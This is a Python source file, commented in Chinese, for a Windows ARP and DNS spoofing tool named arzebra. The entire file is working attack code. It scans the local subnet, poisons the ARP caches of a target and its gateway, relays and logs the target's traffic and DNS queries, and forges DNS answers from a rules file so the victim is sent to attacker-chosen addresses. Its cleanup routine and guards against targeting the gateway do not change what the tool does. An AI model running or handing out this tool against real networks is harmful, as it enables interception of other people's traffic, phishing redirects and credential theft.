#!/usr/bin/env python3
"""
arzebra (Windows 版) - ARP + DNS 欺骗工具

用法（必须管理员 PowerShell）:
  python arzebra_win.py scan
  python arzebra_win.py start <目标IP> [-c dns.yaml]
  python arzebra_win.py stop
  python arzebra_win.py ifaces

说明:
  - 依赖 Npcap（已装）+ scapy
  - 用户态转发（sniff + sendp），不修改系统路由表
  - Ctrl+C 自动恢复 ARP 表
"""

import argparse
import atexit
import json
import os
import re
import subprocess
import sys
import tempfile
import threading
import time

from scapy.all import (
    ARP, Ether, IP, UDP, DNS, DNSRR, srp, sendp, sniff,
    get_if_hwaddr, get_if_addr, conf,
)
from scapy.arch.windows import get_windows_if_list
from rich.console import Console
from rich.layout import Layout
from rich.live import Live
from rich.panel import Panel
from rich.table import Table

STATE_FILE = os.path.join(tempfile.gettempdir(), "arzebra.json")
console = Console()

VENDOR_MAP = {
    "F8-53-29": "Huawei", "00-50-56": "VMware", "00-0C-29": "VMware",
    "9C-C7-D3": "Realtek/Apple", "90-65-84": "Apple", "A4-50-46": "Apple",
    "8C-85-90": "Apple", "68-7D-00": "Cisco", "24-4B-FE": "Xiaomi",
    "64-09-80": "Xiaomi", "74-AC-B9": "Oppo", "38-BC-01": "Vivo",
    "D0-8A-F5": "Samsung", "58-44-98": "Samsung", "FC-A1-3E": "Realtek",
    "30-C5-99": "Realtek", "50-8F-4C": "Xiaomi", "44-8A-5B": "Intel",
}


def vendor(mac):
    return VENDOR_MAP.get(mac[:8].upper().replace(":", "-"), "unknown")


def is_admin():
    try:
        import ctypes
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False


def list_ifaces():
    """返回 [(npf_name, desc, mac, ips)]"""
    out = []
    try:
        for i in get_windows_if_list():
            guid = i.get("guid", "")
            desc = i.get("description", "")
            mac = i.get("mac", "")
            ips = i.get("ips", [])
            if not guid or not mac:
                continue
            # 过滤掉过滤器驱动层
            if any(x in desc for x in ["LightWeight", "QoS Packet", "Filter Driver-0000", "WFP"]):
                continue
            v4 = [x for x in ips if ":" not in x]
            if not v4:
                continue
            npf = f"\\Device\\NPF_{guid}"
            out.append((npf, desc, mac, v4))
    except Exception as e:
        console.print(f"[red]枚举网卡失败: {e}[/red]")
    return out


def pick_iface(prefer="WiFi"):
    cands = list_ifaces()
    if not cands:
        return None
    for npf, desc, mac, ips in cands:
        if prefer.lower() in desc.lower():
            return npf, desc, mac, ips[0]
    npf, desc, mac, ips = cands[0]
    return npf, desc, mac, ips[0]


def get_gateway():
    try:
        out = subprocess.check_output("ipconfig", shell=True).decode("gbk", errors="replace")
        gw = None
        for line in out.splitlines():
            if "Default Gateway" in line or "默认网关" in line:
                m = re.search(r"(\d+\.\d+\.\d+\.\d+)", line)
                if m:
                    gw = m.group(1)
        return gw
    except Exception:
        return None


# ---------- DNS 规则 ----------

class DnsRules:
    def __init__(self):
        self.rules = []

    def load_yaml(self, path):
        self.rules = []
        try:
            with open(path, encoding="utf-8") as f:
                lines = f.readlines()
        except Exception as e:
            console.print(f"[red]读取 {path} 失败: {e}[/red]")
            return False
        cur = {}
        for raw in lines:
            s = raw.strip()
            if not s or s.startswith("#"):
                continue
            if s.startswith("- "):
                if cur.get("match") and cur.get("address"):
                    self._add(cur["match"], cur["address"])
                cur = {}
                s = s[2:].strip()
            if ":" in s:
                k, v = s.split(":", 1)
                k = k.strip().lower()
                v = v.strip().strip('"').strip("'")
                if k in ("match", "domain"):
                    cur["match"] = v
                elif k in ("address", "ip"):
                    cur["address"] = v
        if cur.get("match") and cur.get("address"):
            self._add(cur["match"], cur["address"])
        return len(self.rules) > 0

    def _add(self, pat, addr):
        try:
            self.rules.append((re.compile(pat), addr, pat))
        except re.error as e:
            console.print(f"[red]正则错误 {pat}: {e}[/red]")

    def match(self, qname):
        for rx, addr, pat in self.rules:
            if rx.search(qname):
                return addr, pat
        return None, None

    def __len__(self):
        return len(self.rules)


# ---------- 核心 ----------

class ArpZebra:
    def __init__(self, npf, iface_desc, my_mac, my_ip, target_ip, gateway_ip, dns_rules=None):
        self.npf = npf
        self.iface_desc = iface_desc
        self.my_mac = my_mac
        self.my_ip = my_ip
        self.target_ip = target_ip
        self.gateway_ip = gateway_ip
        self.target_mac = None
        self.gateway_mac = None
        self.dns_rules = dns_rules or DnsRules()

        self.running = False
        self.arp_tx = 0
        self.fwd = 0
        self.rx = 0
        self.bytes_out = 0
        self.bytes_in = 0
        self.dns_seen = []
        self.dns_spoofed = 0
        self.last_error = ""
        self.start_time = 0
        self._lock = threading.Lock()

    def resolve(self, ip, retries=3):
        for _ in range(retries):
            try:
                ans, _u = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                              iface=self.npf, timeout=2, verbose=0)
                for _s, r in ans:
                    return r.hwsrc
            except Exception as e:
                self.last_error = str(e)[:50]
            time.sleep(0.4)
        return None

    def _spoof_loop(self):
        while self.running:
            try:
                p1 = Ether(dst=self.target_mac) / ARP(
                    op=2, psrc=self.gateway_ip, hwsrc=self.my_mac,
                    pdst=self.target_ip, hwdst=self.target_mac)
                p2 = Ether(dst=self.gateway_mac) / ARP(
                    op=2, psrc=self.target_ip, hwsrc=self.my_mac,
                    pdst=self.gateway_ip, hwdst=self.gateway_mac)
                sendp([p1, p2], iface=self.npf, verbose=0)
                with self._lock:
                    self.arp_tx += 2
            except Exception as e:
                self.last_error = str(e)[:60]
            time.sleep(1.5)

    def _dns_reply(self, pkt, qname, fake_ip):
        try:
            resp = (Ether(src=pkt[Ether].dst, dst=pkt[Ether].src) /
                    IP(src=pkt[IP].dst, dst=pkt[IP].src) /
                    UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) /
                    DNS(id=pkt[DNS].id, qr=1, aa=1, rd=1, ra=1, qd=pkt[DNS].qd,
                        an=DNSRR(rrname=qname, type="A", ttl=30, rdata=fake_ip)))
            sendp(resp, iface=self.npf, verbose=0)
            with self._lock:
                self.dns_spoofed += 1
        except Exception as e:
            self.last_error = f"dns:{str(e)[:40]}"

    def _sniff_loop(self):
        def handle(pkt):
            if not self.running:
                return
            try:
                if Ether not in pkt or IP not in pkt:
                    return
                # 只处理发给本机 MAC 的帧
                if pkt[Ether].dst.lower() != self.my_mac.lower():
                    return
                size = len(pkt)
                src, dst = pkt[IP].src, pkt[IP].dst

                with self._lock:
                    self.rx += 1
                    if src == self.target_ip:
                        self.bytes_out += size
                    else:
                        self.bytes_in += size

                # DNS 拦截
                if DNS in pkt and pkt[DNS].qr == 0 and pkt[DNS].qd:
                    try:
                        qname = pkt[DNS].qd.qname.decode(errors="replace").rstrip(".")
                    except Exception:
                        qname = ""
                    if qname:
                        with self._lock:
                            self.dns_seen.append((time.strftime("%H:%M:%S"), qname))
                            if len(self.dns_seen) > 300:
                                self.dns_seen = self.dns_seen[-300:]
                        fake, pat = self.dns_rules.match(qname)
                        if fake:
                            self._dns_reply(pkt, pkt[DNS].qd.qname, fake)
                            return   # 已伪造，不再转发原始查询

                # 用户态转发
                if src == self.target_ip:
                    fwd = Ether(src=self.my_mac, dst=self.gateway_mac) / pkt[IP]
                elif dst == self.target_ip:
                    fwd = Ether(src=self.my_mac, dst=self.target_mac) / pkt[IP]
                else:
                    return
                sendp(fwd, iface=self.npf, verbose=0)
                with self._lock:
                    self.fwd += 1
            except Exception as e:
                pass

        try:
            sniff(iface=self.npf, prn=handle, store=False,
                  filter=f"host {self.target_ip}", timeout=7200)
        except Exception as e:
            self.last_error = f"sniff:{str(e)[:50]}"

    def start(self):
        console.print("[yellow]解析 MAC...[/yellow]")
        self.target_mac = self.resolve(self.target_ip)
        if not self.target_mac:
            console.print(f"[red]✗ 目标 {self.target_ip} 无响应[/red]")
            return False
        self.gateway_mac = self.resolve(self.gateway_ip)
        if not self.gateway_mac:
            console.print(f"[red]✗ 网关 {self.gateway_ip} 无响应[/red]")
            return False

        console.print(f"[green]目标 MAC:[/green] {self.target_mac} ({vendor(self.target_mac)})")
        console.print(f"[green]网关 MAC:[/green] {self.gateway_mac} ({vendor(self.gateway_mac)})")

        self.running = True
        self.start_time = time.time()

        threading.Thread(target=self._spoof_loop, daemon=True).start()
        threading.Thread(target=self._sniff_loop, daemon=True).start()

        try:
            with open(STATE_FILE, "w", encoding="utf-8") as f:
                json.dump({"pid": os.getpid(), "npf": self.npf,
                           "target_ip": self.target_ip, "target_mac": self.target_mac,
                           "gateway_ip": self.gateway_ip, "gateway_mac": self.gateway_mac,
                           "my_mac": self.my_mac}, f)
        except Exception:
            pass
        return True

    def restore(self, rounds=5):
        if not self.target_mac or not self.gateway_mac:
            return
        try:
            p1 = Ether(dst=self.target_mac) / ARP(
                op=2, psrc=self.gateway_ip, hwsrc=self.gateway_mac,
                pdst=self.target_ip, hwdst=self.target_mac)
            p2 = Ether(dst=self.gateway_mac) / ARP(
                op=2, psrc=self.target_ip, hwsrc=self.target_mac,
                pdst=self.gateway_ip, hwdst=self.gateway_mac)
            for _ in range(rounds):
                sendp([p1, p2], iface=self.npf, verbose=0)
                time.sleep(0.25)
        except Exception:
            pass

    def render(self):
        layout = Layout()
        layout.split_column(Layout(name="head", size=7),
                            Layout(name="body", size=9),
                            Layout(name="dns"))
        el = int(time.time() - self.start_time) if self.start_time else 0
        h, m, s = el // 3600, (el % 3600) // 60, el % 60

        head = Table.grid(padding=(0, 2))
        head.add_column(style="bold cyan"); head.add_column()
        head.add_row("网卡", f"{self.iface_desc} ({self.my_ip})")
        head.add_row("目标", f"[bold yellow]{self.target_ip}[/bold yellow] {self.target_mac} ({vendor(self.target_mac)})")
        head.add_row("网关", f"{self.gateway_ip} {self.gateway_mac}")
        head.add_row("DNS", f"{len(self.dns_rules)} 条 | 已伪造 [green]{self.dns_spoofed}[/green]")
        head.add_row("状态", f"[bold green]运行中[/bold green] {h:02d}:{m:02d}:{s:02d}")
        layout["head"].update(Panel(head, title="arpZebra (Windows)", border_style="green"))

        st = Table(show_header=True, header_style="bold magenta", expand=True)
        st.add_column("指标", style="dim"); st.add_column("数值", justify="right")
        st.add_row("ARP 发送", str(self.arp_tx))
        st.add_row("转发包数", str(self.fwd))
        st.add_row("捕获包数", str(self.rx))
        st.add_row("目标发出", f"{self.bytes_out/1024:.1f} KB")
        st.add_row("目标接收", f"{self.bytes_in/1024:.1f} KB")
        st.add_row("DNS 查询", str(len(self.dns_seen)))
        if self.last_error:
            st.add_row("错误", f"[red]{self.last_error}[/red]")
        layout["body"].update(Panel(st, title="统计", border_style="cyan"))

        tbl = Table(show_header=True, header_style="bold blue", expand=True)
        tbl.add_column("时间", width=10); tbl.add_column("域名", ratio=3); tbl.add_column("处理", width=20)
        with self._lock:
            recent = list(self.dns_seen[-9:])
        if recent:
            for t, name in reversed(recent):
                fake, _p = self.dns_rules.match(name)
                tbl.add_row(t, name, f"[green]→ {fake}[/green]" if fake else "[dim]转发[/dim]")
        else:
            tbl.add_row("--", "[dim]等待 DNS...[/dim]", "")
        layout["dns"].update(Panel(tbl, title="实时 DNS", border_style="blue"))
        return layout


# ---------- 命令 ----------

def cmd_ifaces(_a):
    tbl = Table(title="网卡", header_style="bold cyan")
    tbl.add_column("描述"); tbl.add_column("MAC"); tbl.add_column("IPv4")
    for npf, desc, mac, ips in list_ifaces():
        tbl.add_row(desc[:40], mac, ", ".join(ips[:2]))
    console.print(tbl)


def cmd_scan(args):
    if not is_admin():
        console.print("[red]需要管理员权限！右键 PowerShell → 以管理员身份运行[/red]")
        return
    npf, desc, mac, ip = pick_iface(args.iface or "WiFi")
    console.print(f"[yellow]网卡:[/yellow] {desc}\n[yellow]本机:[/yellow] {ip}  {mac}")
    prefix = ".".join(ip.split(".")[:3])
    target = f"{prefix}.0/24"
    console.print(f"[yellow]扫描 {target} ...[/yellow]")
    ans, _u = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=target),
                  iface=npf, timeout=4, verbose=0)
    tbl = Table(title=f"设备 ({len(ans)})", header_style="bold cyan")
    tbl.add_column("#", width=3); tbl.add_column("IP", style="yellow")
    tbl.add_column("MAC"); tbl.add_column("厂商"); tbl.add_column("备注", style="dim")
    gw = get_gateway()
    for i, (_s, r) in enumerate(sorted(ans, key=lambda x: x[1].psrc), 1):
        note = "本机" if r.psrc == ip else ("网关" if r.psrc == gw else "")
        tbl.add_row(str(i), r.psrc, r.hwsrc, vendor(r.hwsrc), note)
    console.print(tbl)
    if not ans:
        console.print("[red]没扫到设备[/red]")


def cmd_start(args):
    if not is_admin():
        console.print("[red]需要管理员权限！[/red]")
        return
    npf, desc, mac, ip = pick_iface(args.iface or "WiFi")
    gw = args.gateway or get_gateway()
    if not gw:
        console.print("[red]找不到网关[/red]"); return
    t = args.target
    if t == gw:
        console.print("[red]✗ 禁止打网关[/red]"); return
    if t == ip:
        console.print("[red]✗ 禁止打本机[/red]"); return
    if t.endswith(".255") or t.endswith(".0"):
        console.print("[red]✗ 广播地址[/red]"); return
    if "/" in t:
        console.print("[red]✗ 不支持网段[/red]"); return

    rules = DnsRules()
    if args.dns_config and rules.load_yaml(args.dns_config):
        console.print(f"[green]DNS 规则 {len(rules)} 条[/green]")

    console.print(Panel.fit(
        f"[bold]目标:[/bold] {t}\n[bold]网关:[/bold] {gw}\n"
        f"[bold]网卡:[/bold] {desc} ({ip})\n[bold]DNS:[/bold] {len(rules)} 条\n\n"
        "[dim]Ctrl+C 停止并恢复[/dim]", title="确认", border_style="yellow"))

    z = ArpZebra(npf, desc, mac, ip, t, gw, rules)
    if not z.start():
        return

    done = {"v": False}

    def cleanup():
        if done["v"]:
            return
        done["v"] = True
        z.running = False
        z.restore()
        try:
            os.remove(STATE_FILE)
        except Exception:
            pass

    def on_sig(_s, _f):
        cleanup()
        sys.stderr.write("\n[arzebra] 已恢复 ARP 表\n")
        os._exit(0)

    import signal
    for sg in (signal.SIGINT, signal.SIGTERM):
        try:
            signal.signal(sg, on_sig)
        except Exception:
            pass
    atexit.register(cleanup)

    try:
        with Live(z.render(), refresh_per_second=4, screen=True) as live:
            while z.running:
                time.sleep(0.25)
                live.update(z.render())
    except KeyboardInterrupt:
        pass
    finally:
        cleanup()
        console.print("[green]✓ 已恢复[/green]")


def cmd_stop(_a):
    try:
        with open(STATE_FILE, encoding="utf-8") as f:
            st = json.load(f)
    except Exception:
        console.print("[yellow]没有运行中的任务[/yellow]"); return
    npf = st["npf"]
    p1 = Ether(dst=st["target_mac"]) / ARP(op=2, psrc=st["gateway_ip"], hwsrc=st["gateway_mac"],
                                           pdst=st["target_ip"], hwdst=st["target_mac"])
    p2 = Ether(dst=st["gateway_mac"]) / ARP(op=2, psrc=st["target_ip"], hwsrc=st["target_mac"],
                                            pdst=st["gateway_ip"], hwdst=st["gateway_mac"])
    for _ in range(5):
        sendp([p1, p2], iface=npf, verbose=0)
        time.sleep(0.25)
    try:
        os.remove(STATE_FILE)
    except Exception:
        pass
    console.print("[green]✓ 已恢复[/green]")


def main():
    p = argparse.ArgumentParser(prog="arzebra-win")
    sub = p.add_subparsers(dest="cmd")
    s0 = sub.add_parser("ifaces"); s0.set_defaults(func=cmd_ifaces)
    s1 = sub.add_parser("scan"); s1.add_argument("iface", nargs="?"); s1.set_defaults(func=cmd_scan)
    s2 = sub.add_parser("start")
    s2.add_argument("target")
    s2.add_argument("--iface")
    s2.add_argument("--gateway", "-g")
    s2.add_argument("--dns-config", "-c")
    s2.set_defaults(func=cmd_start)
    s3 = sub.add_parser("stop"); s3.set_defaults(func=cmd_stop)
    a = p.parse_args()
    if not getattr(a, "func", None):
        p.print_help(); return
    a.func(a)


if __name__ == "__main__":
    main()
